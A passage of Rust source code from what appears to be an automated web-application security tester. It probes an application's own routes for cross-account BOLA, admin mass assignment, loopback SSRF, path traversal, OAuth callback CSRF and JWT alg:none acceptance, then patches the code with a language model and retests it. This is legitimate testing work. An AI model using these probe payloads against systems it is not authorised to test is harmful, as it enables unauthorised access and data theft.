    let new_role = extract_json_string_field(esc_body, "role").unwrap_or_default();
    let escalated = esc_status == Some(200)
        && (new_role.eq_ignore_ascii_case("admin")
            || esc_body.contains("\"is_admin\":true")
            || esc_body.contains("\"is_admin\": true"));

    // Always immediately roll back Actor A's role so subsequent authorization probes remain clean!
    let rollback_payload = serde_json::json!({
        "role": baseline_role,
        "is_admin": false,
        "isAdmin": false
    })
    .to_string();
    if let Ok(rb_req) = build_wire_request(
        &candidate.method,
        address,
        &self_path,
        Some(actor_a_header),
        Some(&rollback_payload),
    ) {
        let _ = replay_request(address, &rb_req);
    }

    if escalated {
        let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
            format!(
                "Privilege escalation via mass assignment (role -> admin) on {} {self_path}",
                candidate.method
            )
        });
        let finding = Finding {
            title,
            request: esc_req,
            response: esc_resp,
            source: candidate.source.clone(),
            line: candidate.line,
            severity: Some("high".to_string()),
            category: Some("mass_assignment".to_string()),
            evidence_refs: Vec::new(),
            retest: Some(RetestTarget {
                address,
                owner_request: baseline_req,
            }),
        };
        return Ok(Some((
            RouteProbeSummary {
                method: candidate.method.clone(),
                path: self_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: esc_status,
                owner_status: baseline_status,
                verdict: "exposed",
                oracle: "mass_assignment",
            },
            finding,
        )));
    }
    Ok(None)
}

fn try_nested_invariant_drift_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    actor_b_header: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if candidate.method != "GET" || count_route_params(&candidate.pattern) < 2 {
        return Ok(None);
    }

    let pool_for_param = |param_seg: &str| -> Vec<String> {
        let lower = param_seg.to_ascii_lowercase();
        if lower.contains("workspace") || lower.contains("org") || lower.contains("tenant") || lower.contains("slug") {
            let mut v = harvested.slugs.clone();
            if v.is_empty() {
                v.extend(["alpha".to_string(), "beta".to_string()]);
            }
            v
        } else if lower.contains("project") || lower.contains("team") || lower.contains("board") {
            let mut v = harvested.small_ints.clone();
            if v.is_empty() {
                v.extend(["1".to_string(), "2".to_string()]);
            }
            v
        } else if lower.contains("uuid") {
            harvested.uuids.iter().take(4).cloned().collect()
        } else {
            let mut v = harvested.resource_ints.clone();
            if v.is_empty() {
                v.extend(harvested.uuids.iter().take(2).cloned());
            }
            v
        }
    };

    let segs: Vec<&str> = candidate.pattern.split('/').filter(|s| !s.is_empty()).collect();
    let param_positions: Vec<usize> = segs
        .iter()
        .enumerate()
        .filter_map(|(i, s)| is_param_segment(s).then_some(i))
        .collect();
    if param_positions.len() < 2 {
        return Ok(None);
    }

    let pools: Vec<Vec<String>> = param_positions
        .iter()
        .map(|&pos| pool_for_param(segs[pos]))
        .collect();
    if pools.iter().any(|p| p.len() < 2) {
        return Ok(None);
    }

    let build_from_idx = |parent_idx: usize, leaf_idx: usize| -> String {
        let mut built: Vec<String> = segs.iter().map(|s| (*s).to_string()).collect();
        for (k, &seg_pos) in param_positions.iter().enumerate() {
            let pick = if k + 1 == param_positions.len() {
                leaf_idx
            } else {
                parent_idx
            };
            if let Some(val) = pools[k].get(pick) {
                built[seg_pos] = val.clone();
            }
        }
        format!("/{}", built.join("/"))
    };

    let valid_a_path = build_from_idx(0, 0);
    let valid_b_path = build_from_idx(1, 1);
    let mismatched_path = build_from_idx(0, 1);
    if valid_a_path == mismatched_path || valid_b_path == mismatched_path {
        return Ok(None);
    }

    let req_a = build_wire_request("GET", address, &valid_a_path, Some(actor_a_header), None)?;
    let req_b = build_wire_request("GET", address, &valid_b_path, Some(actor_b_header), None)?;
    let req_unauth = build_wire_request("GET", address, &mismatched_path, None, None)?;
    let req_mismatch = build_wire_request("GET", address, &mismatched_path, Some(actor_a_header), None)?;

    let resp_a = replay_request(address, &req_a)?;
    let resp_b = replay_request(address, &req_b)?;
    let resp_unauth = replay_request(address, &req_unauth)?;
    let resp_mismatch = replay_request(address, &req_mismatch)?;

    let status_a = http_status(&resp_a);
    let status_b = http_status(&resp_b);
    let status_unauth = http_status(&resp_unauth);
    let status_mismatch = http_status(&resp_mismatch);

    let body_a = http_body(&resp_a).trim();
    let body_b = http_body(&resp_b).trim();
    let body_mismatch = http_body(&resp_mismatch).trim();

    if status_a == Some(200)
        && status_b == Some(200)
        && status_mismatch == Some(200)
        && matches!(status_unauth, Some(401 | 403))
        && !body_mismatch.is_empty()
        && body_mismatch != body_a
        && (body_mismatch == body_b || body_mismatch.contains(&pools.last().unwrap()[1]) || body_b.len() >= 12)
    {
        let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
            format!(
                "Nested parent/child scope invariant drift on GET {mismatched_path}"
            )
        });
        let finding = Finding {
            title,
            request: req_mismatch,
            response: resp_mismatch,
            source: candidate.source.clone(),
            line: candidate.line,
            severity: Some("high".to_string()),
            category: Some("nested_scope_bypass".to_string()),
            evidence_refs: Vec::new(),
            retest: Some(RetestTarget {
                address,
                owner_request: req_a,
            }),
        };
        return Ok(Some((
            RouteProbeSummary {
                method: "GET".to_string(),
                path: mismatched_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: status_mismatch,
                owner_status: status_a,
                verdict: "exposed",
                oracle: "nested_scope_bypass",
            },
            finding,
        )));
    }
    Ok(None)
}

fn probe_candidate_route(
    root: &Path,
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    actor_b_header: &str,
    sample_id: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<(RouteProbeSummary, Option<Finding>)> {
    let owner_id = extract_actor_identifier(actor_b_header);
    let lower_pat = candidate.pattern.to_ascii_lowercase();

    // 1. GraphQL Query & Mutation BOLA Oracle
    if candidate.method == "POST" && lower_pat.contains("graphql") {
        if let Some((summary, finding)) = try_graphql_bola_oracle(
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            sample_id,
            harvested,
            title_override,
        )? {
            return Ok((summary, Some(finding)));
        }
        return Ok((
            RouteProbeSummary {
                method: "POST".to_string(),
                path: candidate.probe_path.clone(),
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: None,
                owner_status: None,
                verdict: "not_reproduced",
                oracle: "graphql_bola",
            },
            None,
        ));
    }

    // 2. OAuth / SSO Callback CSRF Oracle
    if candidate.method == "GET"
        && (lower_pat.contains("oauth") || lower_pat.contains("saml") || lower_pat.contains("sso"))
        && lower_pat.contains("callback")
    {
        if let Some((summary, finding)) = try_oauth_callback_csrf_oracle(
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            title_override,
        )? {
            return Ok((summary, Some(finding)));
        }
    }

    // 3. Path Traversal Oracle on file/path-serving GET routes
    if candidate.method == "GET"
        && candidate.has_param
        && (lower_pat.contains("<path:")
            || lower_pat.contains("file")
            || lower_pat.contains("download")
            || lower_pat.contains("asset"))
        && let Some((summary, finding)) =
            try_path_traversal_oracle(root, address, candidate, actor_a_header, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 4. Nested Parent/Child Scope Invariant Drift Oracle
    if candidate.method == "GET"
        && count_route_params(&candidate.pattern) >= 2
        && (lower_pat.contains("workspace")
            || lower_pat.contains("project")
            || lower_pat.contains("org")
            || lower_pat.contains("tenant"))
        && let Some((summary, finding)) = try_nested_invariant_drift_oracle(
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            harvested,
            title_override,
        )?
    {
        return Ok((summary, Some(finding)));
    }

    // 5. Safe loopback-only POST/PUT SSRF preview check (never targets anything outside loopback `address`)
    let is_preview_ssrf = matches!(candidate.method.as_str(), "POST" | "PUT")
        && !candidate.has_param
        && (lower_pat.contains("preview")
            || lower_pat.contains("fetch")
            || lower_pat.contains("test")
            || lower_pat.contains("webhook")
            || lower_pat.contains("proxy"));
    if is_preview_ssrf {
        let payload = format!(r#"{{"url":"http://{address}/internal/secrets"}}"#);
        let cross_request = build_wire_request(
            &candidate.method,
            address,
            &candidate.probe_path,
            Some(actor_a_header),
            Some(&payload),
        )?;
        let owner_request = build_wire_request(
            &candidate.method,
            address,
            &candidate.probe_path,
            Some(actor_b_header),
            Some(&payload),
        )?;
        let owner_response = replay_request(address, &owner_request)?;
        let cross_response = replay_request(address, &cross_request)?;
        let owner_status = http_status(&owner_response);
        let cross_status = http_status(&cross_response);
        let cross_body = http_body(&cross_response).trim();

        if cross_status == Some(200) && !cross_body.is_empty() && body_looks_sensitive(cross_body) {
            let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                format!(
                    "Loopback SSRF / secret exposure on {} {}",
                    candidate.method, candidate.probe_path
                )
            });
            let finding = Finding {
                title,
                request: cross_request,
                response: cross_response,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("ssrf".to_string()),
                evidence_refs: Vec::new(),
                retest: Some(RetestTarget {
                    address,
                    owner_request,
                }),
            };
            return Ok((
                RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: "exposed",
                    oracle: "ssrf",
                },
                Some(finding),
            ));
        }
        return Ok((
            RouteProbeSummary {
                method: candidate.method.clone(),
                path: candidate.probe_path.clone(),
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: cross_status,
                owner_status,
                verdict: if matches!(cross_status, Some(401 | 403 | 404)) {
                    "blocked"
                } else {
                    "not_reproduced"
                },
                oracle: "ssrf",
            },
            None,
        ));
    }

    // 6. Multi-method Cross-Account BOLA Oracle (GET / POST / PATCH / PUT / DELETE)
    let is_mutation_method = matches!(candidate.method.as_str(), "POST" | "PATCH" | "PUT" | "DELETE");
    let paths_to_try = candidate_probe_paths(candidate, owner_id.as_deref(), sample_id, harvested);
    let mut last_summary = RouteProbeSummary {
        method: candidate.method.clone(),
        path: candidate.probe_path.clone(),
        source: candidate.source.clone(),
        line: candidate.line,
        cross_user_status: None,
        owner_status: None,
        verdict: "not_reproduced",
        oracle: if is_mutation_method { "bola_mutation" } else { "bola" },
    };

    for probe_path in paths_to_try {
        if is_mutation_method {
            // Capture pre-mutation body via GET (if supported) so we can cleanly restore owner state
            let pre_get_body = build_wire_request("GET", address, &probe_path, Some(actor_b_header), None)
                .ok()
                .and_then(|req| replay_request(address, &req).ok())
                .and_then(|resp| {
                    (http_status(&resp) == Some(200))
                        .then(|| extract_json_string_field(http_body(&resp).trim(), "body"))
                        .flatten()
                });

            let owner_noop_payload = "{}";
            let probe_write_payload = r#"{"body":"august-bola-mutation-probe"}"#;
            let owner_request = build_wire_request(
                &candidate.method,
                address,
                &probe_path,
                Some(actor_b_header),
                Some(owner_noop_payload),
            )?;
            let unauth_request = build_wire_request(
                &candidate.method,
                address,
                &probe_path,
                None,
                Some(probe_write_payload),
            )?;
            let cross_request = build_wire_request(
                &candidate.method,
                address,
                &probe_path,
                Some(actor_a_header),
                Some(probe_write_payload),
            )?;

            let owner_response = replay_request(address, &owner_request)?;
            let owner_status = http_status(&owner_response);
            if owner_status == Some(404) {
                last_summary = RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: probe_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: None,
                    owner_status,
                    verdict: "not_found",
                    oracle: "bola_mutation",
                };
                continue;
            }

            let unauth_status = replay_request(address, &unauth_request)
                .ok()
                .and_then(|r| http_status(&r));
            let cross_response = replay_request(address, &cross_request)?;
            let cross_status = http_status(&cross_response);
            let cross_body = http_body(&cross_response).trim();

            // Restore original body if we mutated owner's document
            if let Some(orig) = &pre_get_body {
                let restore_json = serde_json::json!({ "body": orig }).to_string();
                if let Ok(restore_req) = build_wire_request(
                    &candidate.method,
                    address,
                    &probe_path,
                    Some(actor_b_header),
                    Some(&restore_json),
                ) {
                    let _ = replay_request(address, &restore_req);
                }
            }

            if owner_status == Some(200)
                && cross_status == Some(200)
                && !cross_body.is_empty()
                && matches!(unauth_status, Some(401 | 403))
            {
                let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                    format!(
                        "Cross-account mutation BOLA on {} {probe_path}",
                        candidate.method
                    )
                });
                let finding = Finding {
                    title,
                    request: cross_request,
                    response: cross_response,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("bola_mutation".to_string()),
                    evidence_refs: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request,
                    }),
                };
                return Ok((
                    RouteProbeSummary {
                        method: candidate.method.clone(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "exposed",
                        oracle: "bola_mutation",
                    },
                    Some(finding),
                ));
            }

            // 7. If cross-account mutation was properly blocked (403), test self-target Mass Assignment!
            if (lower_pat.contains("profile")
                || lower_pat.contains("account")
                || lower_pat.contains("user")
                || lower_pat.contains("settings"))
                && let Some((ma_summary, ma_finding)) =
                    try_mass_assignment_oracle(address, candidate, actor_a_header, title_override)?
            {
                return Ok((ma_summary, Some(ma_finding)));
            }

            return Ok((
                RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: probe_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: if matches!(cross_status, Some(401 | 403 | 404)) && owner_status == Some(200) {
                        "blocked"
                    } else {
                        "not_reproduced"
                    },
                    oracle: "bola_mutation",
                },
                None,
            ));
        }

        let cross_request = build_wire_request("GET", address, &probe_path, Some(actor_a_header), None)?;
        let owner_request = build_wire_request("GET", address, &probe_path, Some(actor_b_header), None)?;
        let unauth_request = build_wire_request("GET", address, &probe_path, None, None)?;

        let owner_response = replay_request(address, &owner_request)?;
        let cross_response = replay_request(address, &cross_request)?;
        let owner_status = http_status(&owner_response);
        let cross_status = http_status(&cross_response);

        if owner_status == Some(404) && cross_status == Some(404) {
            last_summary = RouteProbeSummary {
                method: "GET".to_string(),
                path: probe_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: cross_status,
                owner_status,
                verdict: "not_found",
                oracle: "bola",
            };
            continue;
        }

        // 8. If standard header auth returned 401, test JWT alg:none / unsigned token acceptance
        if owner_status == Some(401)
            && cross_status == Some(401)
            && (lower_pat.contains("jwt")
                || lower_pat.contains("token")
                || lower_pat.contains("profile")
                || lower_pat.contains("auth")
                || http_body(&owner_response).to_ascii_lowercase().contains("token"))
            && let Some((jwt_summary, jwt_finding)) =
                try_jwt_alg_none_oracle(address, candidate, &probe_path, harvested, title_override)?
        {
            return Ok((jwt_summary, Some(jwt_finding)));
        }

        if owner_status == Some(200) && cross_status == Some(200) {
            let owner_body = http_body(&owner_response).trim();
            let cross_body = http_body(&cross_response).trim();
            if owner_body.is_empty() || cross_body.is_empty() {
                return Ok((
                    RouteProbeSummary {
                        method: "GET".to_string(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "empty_200_skipped",
                        oracle: "bola",
                    },
                    None,
                ));
            }

            // Always run an anonymous baseline check to prevent false positives on public endpoints (e.g. /health).
            let unauth_same_200 = replay_request(address, &unauth_request)
                .ok()
                .is_some_and(|resp| {
                    http_status(&resp) == Some(200) && http_body(&resp).trim() == owner_body
                });

            if unauth_same_200 {
                let sensitive_path_or_body = body_looks_sensitive(owner_body)
                    || probe_path.to_ascii_lowercase().contains("secret")
                    || probe_path.to_ascii_lowercase().contains("internal")
                    || probe_path.to_ascii_lowercase().contains("draft")
                    || probe_path.to_ascii_lowercase().contains("admin");
                if is_public_health_like(&probe_path) || !sensitive_path_or_body {
                    return Ok((
                        RouteProbeSummary {
                            method: "GET".to_string(),
                            path: probe_path,
                            source: candidate.source.clone(),
                            line: candidate.line,
                            cross_user_status: cross_status,
                            owner_status,
                            verdict: "public_endpoint_skipped",
                            oracle: "public_guard",
                        },
                        None,
                    ));
                }
                let title = title_override
                    .map(ToString::to_string)
                    .unwrap_or_else(|| {
                        format!("Unauthenticated sensitive data exposure on GET {probe_path}")
                    });
                let finding = Finding {
                    title,
                    request: unauth_request,
                    response: cross_response,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("unauthenticated_exposure".to_string()),
                    evidence_refs: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request,
                    }),
                };
                return Ok((
                    RouteProbeSummary {
                        method: "GET".to_string(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "exposed",
                        oracle: "unauthenticated_exposure",
                    },
                    Some(finding),
                ));
            }

            let title = title_override
                .map(ToString::to_string)
                .unwrap_or_else(|| {
                    format!("Cross-account authorization bypass on GET {probe_path}")
                });
            let finding = Finding {
                title,
                request: cross_request,
                response: cross_response,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("bola".to_string()),
                evidence_refs: Vec::new(),
                retest: Some(RetestTarget {
                    address,
                    owner_request,
                }),
            };
            return Ok((
                RouteProbeSummary {
                    method: "GET".to_string(),
                    path: probe_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: "exposed",
                    oracle: "bola",
                },
                Some(finding),
            ));
        }

        let verdict = match (cross_status, owner_status) {
            (Some(401 | 403 | 404), Some(200)) => "blocked",
            (Some(401 | 403), Some(401 | 403)) => "blocked",
            _ => "not_reproduced",
        };
        return Ok((
            RouteProbeSummary {
                method: "GET".to_string(),
                path: probe_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: cross_status,
                owner_status,
                verdict,
                oracle: "bola",
            },
            None,
        ));
    }

    Ok((last_summary, None))
}

fn route_attack_priority(r: &DiscoveredRoute) -> u8 {
    if is_public_health_like(&r.pattern) {
        return 9;
    }
    let lower = r.pattern.to_ascii_lowercase();
    if r.sibling_rbac_outlier {
        return 0;
    }
    if r.has_param
        || lower.contains("graphql")
        || lower.contains("oauth")
        || lower.contains("jwt")
        || lower.contains("preview")
        || lower.contains("webhook")
        || lower.contains("profile")
        || lower.contains("admin")
        || lower.contains("internal")
    {
        return 1;
    }
    5
}

#[allow(clippy::too_many_arguments)]
pub fn run_attack(
    root: &Path,
    address: SocketAddr,
    explicit_path: Option<&str>,
    actor_a_header: &str,
    actor_b_header: &str,
    source_arg: Option<&str>,
    title_override: Option<&str>,
    sample_id: &str,
    changed_since: Option<&str>,
    max_routes: usize,
    credentials: Option<&Credentials>,
    offline: bool,
) -> Result<AttackOutcome> {
    let canonical_root = root.canonicalize().context("Cannot resolve project root")?;

    let candidates: Vec<DiscoveredRoute> = if let Some(route_path) = explicit_path {
        let (source_rel, source_line) =
            parse_source_arg(&canonical_root, source_arg, route_path)?;
        vec![DiscoveredRoute {
            method: "GET".to_string(),
            pattern: route_path.to_string(),
            probe_path: route_path.to_string(),
            framework: "explicit",
            source: source_rel,
            line: source_line,
            has_param: true,
            has_auth_hint: false,
            sibling_rbac_outlier: false,
        }]
    } else {
        let changed_filter = match changed_since {
            Some(base_ref) => Some(changed_files_since(&canonical_root, base_ref)?),
            None => None,
        };
        let surface = discover_surface(&canonical_root, sample_id, changed_filter.as_ref())?;
        let mut eligible: Vec<DiscoveredRoute> = surface
            .routes
            .into_iter()
            .filter(|r| matches!(r.method.as_str(), "GET" | "POST" | "PATCH" | "PUT" | "DELETE"))
            .collect();
        eligible.sort_by_key(route_attack_priority);
        eligible.into_iter().take(max_routes.max(1)).collect()
    };

    if candidates.is_empty() {
        return Ok(AttackOutcome {
            exposed: false,
            routes_discovered: 0,
            routes_probed: 0,
            exposed_count: 0,
            primary_finding_path: None,
            findings_list_path: None,
            model_note: None,
            probes: Vec::new(),
            findings: Vec::new(),
            summary: "No matching HTTP routes discovered to probe.".to_string(),
        });
    }

    let actor_a_id = extract_actor_identifier(actor_a_header);
    let owner_b_id = extract_actor_identifier(actor_b_header);
    let mut harvested = harvest_context_from_sources(
        &canonical_root,
        &candidates,
        actor_a_id.as_deref(),
        owner_b_id.as_deref(),
    );

    let model_note = if !offline
        && let Some(creds) = credentials
    {
        let route_summary = candidates
            .iter()
            .take(8)
            .map(|r| format!("{} {} ({}:{}, auth_hint={})", r.method, r.probe_path, r.source, r.line, r.has_auth_hint))
            .collect::<Vec<_>>()
            .join("; ");
        let prompt = format!(
            "Discovered candidate routes: {route_summary}. State in one short sentence which route is highest risk for cross-account BOLA or SSRF between Actor A and Owner B."
        );
        call_cybercart_completion(
            creds,
            "august-cybercart-flash",
            "You are August Cyber's offensive test planner. Reply in one concise plain-English sentence with no markdown.",
            &prompt,
            140,
        )
        .ok()
    } else {
        None
    };

    let routes_discovered = candidates.len();
    let mut probes = Vec::new();
    let mut findings = Vec::new();
    let mut unused_b_map = BTreeMap::<String, usize>::new();
    let _ = &mut unused_b_map;

    for candidate in &candidates {
        let (probe_summary, maybe_finding) = probe_candidate_route(
            &canonical_root,
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            sample_id,
            &harvested,
            title_override,
        )?;
        probes.push(probe_summary);
        if let Some(confirmed) = maybe_finding {
            for u in extract_uuids_from_str(&confirmed.response) {
                if !harvested.uuids.contains(&u) {
                    harvested.uuids.push(u);
                }
            }
            append_trajectory(
                &canonical_root,
                "exploit_verified",
                &confirmed,
                Some(200),
                Some(200),
                None,
            )?;
            findings.push(confirmed);
        }
    }

    let mut primary_finding_path = None;
    let mut findings_list_path = None;
    if let Some(first_finding) = findings.first() {
        primary_finding_path = Some(save_finding(&canonical_root, first_finding)?);
        findings_list_path = Some(save_findings_list(&canonical_root, &findings)?);
    }

    let exposed_count = findings.len();
    let summary = if exposed_count > 0 {
        format!(
            "Confirmed {} cross-account exposure(s) across {} probed route(s)",
            exposed_count,
            probes.len()
        )
    } else {
        format!(
            "All {} probed route(s) blocked unauthorized cross-account access",
            probes.len()
        )
    };

    Ok(AttackOutcome {
        exposed: exposed_count > 0,
        routes_discovered,
        routes_probed: probes.len(),
        exposed_count,
        primary_finding_path,
        findings_list_path,
        model_note,
        probes,
        findings,
        summary,
    })
}

fn extract_json_object(raw: &str) -> Result<&str> {
    let start = raw
        .find('{')
        .context("Model output did not contain a JSON object")?;
    let end = raw
        .rfind('}')
        .context("Model output did not contain a closing '}'")?;
    ensure!(end > start, "Malformed JSON object in model output");
    Ok(&raw[start..=end])
}

pub fn run_fix(
    root: &Path,
    credentials: &Credentials,
    model: &str,
    apply: bool,
    verify: bool,
    reload_cmd: Option<&str>,
    max_attempts: usize,
) -> Result<FixOutcome> {
    let attempts_cap = max_attempts.clamp(1, 5);
    let recorded = load_finding(root)?;
    let source_path = validate_source(&recorded.root, &recorded.finding.source)?;
    let original_source =
        fs::read_to_string(&source_path).context("Cannot read vulnerable source file")?;

    let lines: Vec<&str> = original_source.lines().collect();
    let focus_line = recorded.finding.line as usize;
    let start_idx = focus_line.saturating_sub(35);
    let end_idx = (focus_line + 35).min(lines.len());
    let window = lines[start_idx..end_idx].join("\n");

    let system_prompt = "You are August Cyber's automated remediation engine. Return ONLY valid JSON with keys \"old_code\", \"new_code\", and \"explanation\". \"old_code\" must match an exact unique substring from the provided file window so replacing it enforces object ownership (returning 403 Forbidden to unauthorized actors while preserving 200 OK for the legitimate owner). Do not wrap in markdown fences.";

    let mut prior_feedback = String::new();
    let mut backup_path = None;

    for attempt in 1..=attempts_cap {
        let user_prompt = format!(
            "Finding: {}\nFile: {} (around line {})\n{}\nCaptured unauthorized request:\n{}\nCaptured unauthorized response:\n{}\n\nFile window:\n{}",
            recorded.finding.title,
            recorded.finding.source,
            recorded.finding.line,
            prior_feedback,
            recorded.finding.request,
            recorded.finding.response,
            window
        );

        let raw_reply =
            call_cybercart_completion(credentials, model, system_prompt, &user_prompt, 1200)?;
        let json_slice = extract_json_object(&raw_reply)?;
        let proposal: ModelPatchProposal = serde_json::from_str(json_slice)
            .context("Model reply did not match {old_code, new_code, explanation} JSON schema")?;

        if proposal.old_code.is_empty() || proposal.old_code == proposal.new_code {
            prior_feedback = "Previous attempt returned an empty or identical replacement.".into();
            continue;
        }
        let occurrences = original_source.matches(&proposal.old_code).count();
        if occurrences != 1 {
            prior_feedback = format!(
                "Previous attempt old_code matched {occurrences} times; it must match exactly 1 unique block."
            );
            continue;
        }

        let patched_source = original_source.replacen(&proposal.old_code, &proposal.new_code, 1);
        let mut patch_hasher = Sha256::new();
        patch_hasher.update(proposal.old_code.as_bytes());
        patch_hasher.update(b"\n->\n");
        patch_hasher.update(proposal.new_code.as_bytes());
        let patch_sha256 = hex::encode(patch_hasher.finalize());

        if !apply {
            return Ok(FixOutcome {
                applied: false,
                attempts_used: attempt,
                source_file: recorded.finding.source,
                explanation: proposal.explanation,
                old_code: proposal.old_code,
                new_code: proposal.new_code,
                patch_sha256,
                backup_path: None,
                retest: None,
            });
        }

        if backup_path.is_none() {
            let august_dir = ensure_safe_august_dir(&recorded.root)?;
            let backups_dir = august_dir.join("backups");
            fs::create_dir_all(&backups_dir).context("Cannot create .august-cyber/backups")?;
            let bak_file = backups_dir.join(format!("{}.bak", &patch_sha256[..16]));
            fs::write(&bak_file, &original_source).context("Cannot save pre-patch backup")?;
            backup_path = Some(bak_file);
        }

        fs::write(&source_path, &patched_source).context("Cannot write patched source file")?;

        if let Some(cmd) = reload_cmd {
            let status = Command::new("sh")
                .args(["-c", cmd])
                .current_dir(&recorded.root)
                .status()
                .context("Failed executing --reload-cmd")?;
            if !status.success() {
                fs::write(&source_path, &original_source)
                    .context("Cannot restore original source after reload failure")?;
                prior_feedback =
                    "Previous patch failed to compile or reload via --reload-cmd.".into();
                continue;
            }
        }

        if !verify {
            return Ok(FixOutcome {
                applied: true,
                attempts_used: attempt,
                source_file: recorded.finding.source,
                explanation: proposal.explanation,
                old_code: proposal.old_code,
                new_code: proposal.new_code,
                patch_sha256,
                backup_path,
                retest: None,
            });
        }

        let retest_result = replay_finding(&recorded.finding)?;
        if retest_result.verdict == RetestVerdict::Blocked {
            append_trajectory(
                &recorded.root,
                "patch_and_retest_verified",
                &recorded.finding,
                retest_result.cross_user_status,
                retest_result.owner_status,
                Some(patch_sha256.clone()),
            )?;
            return Ok(FixOutcome {
                applied: true,
                attempts_used: attempt,
                source_file: recorded.finding.source,
                explanation: proposal.explanation,
                old_code: proposal.old_code,
                new_code: proposal.new_code,
                patch_sha256,
                backup_path,
                retest: Some(retest_result),
            });
        }

        // Roll back failed candidate patch before retrying or exiting.
        fs::write(&source_path, &original_source)
            .context("Cannot restore original source after unverified retest")?;
        prior_feedback = format!(
            "Previous patch failed live retest ({}: cross-user={:?}, owner={:?}). Enforce 403 for non-owners while keeping 200 for the owner.",
            retest_result.summary, retest_result.cross_user_status, retest_result.owner_status
        );
    }

    bail!(
        "Exhausted {attempts_cap} patch attempt(s) without passing 403/200 retest; original {} has been restored untouched",
        recorded.finding.source
    )
}

#[allow(clippy::too_many_arguments)]
pub fn run_sandbox_attack(
    root: &Path,
    remote_origin: &str,
    explicit_path: Option<&str>,
    actor_a_header: &str,
    actor_b_header: &str,
    sample_id: &str,
    changed_since: Option<&str>,
    max_routes: usize,
    credentials: &Credentials,
) -> Result<AttackOutcome> {
    let parsed_url = url::Url::parse(remote_origin.trim()).context("Invalid --sandbox staging URL")?;
    ensure!(
        parsed_url.scheme() == "https",
        "--sandbox remote target must use https://"
    );
    let domain = parsed_url
        .host_str()
        .context("--sandbox URL requires a domain host")?
        .to_string();
    let clean_origin = parsed_url.origin().ascii_serialization();

    let canonical_root = root.canonicalize().context("Cannot resolve project root")?;
    let candidates: Vec<DiscoveredRoute> = if let Some(route_path) = explicit_path {
        let (source_rel, source_line) = parse_source_arg(&canonical_root, None, route_path)?;
        vec![DiscoveredRoute {
            method: "GET".to_string(),
            pattern: route_path.to_string(),
            probe_path: route_path.to_string(),
            framework: "explicit",
            source: source_rel,
            line: source_line,
            has_param: true,
            has_auth_hint: false,
            sibling_rbac_outlier: false,
        }]
    } else {
        let changed_filter = match changed_since {
            Some(base_ref) => Some(changed_files_since(&canonical_root, base_ref)?),
            None => None,
        };
        discover_surface(&canonical_root, sample_id, changed_filter.as_ref())?
            .routes
            .into_iter()
            .filter(|r| r.method == "GET")
            .take(max_routes.max(1))
            .collect()
    };

    if candidates.is_empty() {
        return Ok(AttackOutcome {
            exposed: false,
            routes_discovered: 0,
            routes_probed: 0,
            exposed_count: 0,
            primary_finding_path: None,
            findings_list_path: None,
            model_note: None,
            probes: Vec::new(),
            findings: Vec::new(),
            summary: "No matching GET routes discovered for remote sandbox probe.".to_string(),
        });
    }

    let sbx = create_sandbox(credentials, &domain, "small", 600, Some("august-cli-attack"))?;
    let mut probes = Vec::new();
    let mut findings = Vec::new();

    let probe_run = (|| -> Result<()> {
        for candidate in &candidates {
            let (owner_status, owner_raw) = probe_https_via_sandbox(
                credentials,
                &sbx.id,
                &clean_origin,
                &candidate.probe_path,
                Some(actor_b_header),
            )?;
            let (cross_status, cross_raw) = probe_https_via_sandbox(
                credentials,
                &sbx.id,
                &clean_origin,
                &candidate.probe_path,
                Some(actor_a_header),
            )?;

            if owner_status == Some(200) && cross_status == Some(200) {
                let finding = Finding {
                    title: format!(
                        "Cross-account authorization bypass on GET {}{}",
                        clean_origin, candidate.probe_path
                    ),
                    request: format!("GET {} HTTP/1.1\r\nHost: {}\r\n{}\r\n\r\n", candidate.probe_path, domain, actor_a_header),
                    response: if cross_raw.is_empty() {
                        "HTTP/1.1 200 OK\r\n\r\n{}".to_string()
                    } else {
                        cross_raw
                    },
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("bola".to_string()),
